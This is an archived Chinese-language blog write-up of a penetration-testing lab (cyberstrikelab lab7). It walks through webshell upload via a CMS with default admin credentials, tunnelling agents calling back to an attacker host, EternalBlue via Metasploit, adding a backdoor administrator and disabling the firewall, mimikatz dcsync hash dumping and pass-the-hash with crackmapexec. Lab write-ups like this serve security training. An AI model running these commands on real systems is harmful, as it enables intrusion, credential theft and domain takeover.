---
title: cyber-lab7
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab7
published_at: '2026-01-14'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- emo
summary: lab7 精简思路\n1 依旧是10主机先拿设立了，发现2个内网主机40与20，40打永恒之蓝然后再创建用户，发现其是域控机子，直接pth打20主机 bagecms-rce 扫c段没扫出啥，直接对10主机扫端口，扫出一个cms\n1
  /index.php?r=admini/public/login 进入后台admin/...
license: 版权归原作者所有
content_hash: sha256:7989981721090019fa075be8510062c5a4837b3c8f4213cd2217c1d95a804651
---

> **原文标题**：cyber-lab7
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab7>
> **发布日期**：2026-01-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab7

精简思路

```
依旧是10主机先拿设立了，发现2个内网主机40与20，40打永恒之蓝然后再创建用户，发现其是域控机子，直接pth打20主机
```

## bagecms-rce

扫c段没扫出啥，直接对10主机扫端口，扫出一个cms

![image-20260114113918692](./images/01.webp)

```
/index.php?r=admini/public/login
```

进入后台admin/admin123456登入,然后模板编辑写马进去

![image-20260114115945077](./images/02.webp)

![image-20260114120203803](./images/03.webp)

## 永恒之蓝

ipconfig发现又内网，上传fscan扫，发现20与40主机，40主机有永恒之蓝

![image-20260114120642283](./images/04.webp)

先打40主机

```
sudo openvpn --config cyberstrikelab.com-lab7.ovpn --keepalive 10 60 --route-nopull --route 192.168.10.0 255.255.255.0 &
```

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

```
proxychains4  msfconsole
use auxiliary/admin/smb/ms17_010_command
set RHOSTS 192.168.20.40
set COMMAND type C:\\flag.txt
run
```

![image-20260114140844302](./images/05.webp)

## PTH

添加一个用户远程登入，这里也给10主机加一个吧

```
set COMMAND 'REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f'
set COMMAND net user xtk 123@abc /add
set COMMAND net localgroup Administrators xtk /add
set COMMAND netsh firewall set opmode disable
```

```
proxychains4 xfreerdp /u:xtk /p:'123@abc' /v:192.168.20.10 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

```
proxychains4 xfreerdp /u:xtk /p:'123@abc' /v:192.168.20.40 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
#/tls-seclevel:0 参数，降低安全验证等级，允许连接旧系统。
```

登入后打`net group "Domain Controllers" /domain`发现是域控服务器，那就是打哈希传递

![image-20260114141619960](./images/06.png)

上传猕猴桃，当然也同时可以上线cs，试试！改一下java版本，之前换成java8了

```
sudo update-alternatives --config java
```

然后上线

```
./teamserver 172.16.233.2 111111
```

转发cs就是上不了？那手打

```
privilege::debug
lsadump::dcsync /domain:cyberstrikelab.com /all
```

![image-20260114151025092](./images/07.png)

```
d8174fc8c5ee7a8e460df2e61d00bd3c
```

```
proxychains4 crackmapexec smb 192.168.20.20 -u administrator -H d8174fc8c5ee7a8e460df2e61d00bd3c  -d cyberstrikelab.com -x "type C:\\flag.txt"
```

![image-20260114151149756](./images/08.webp)
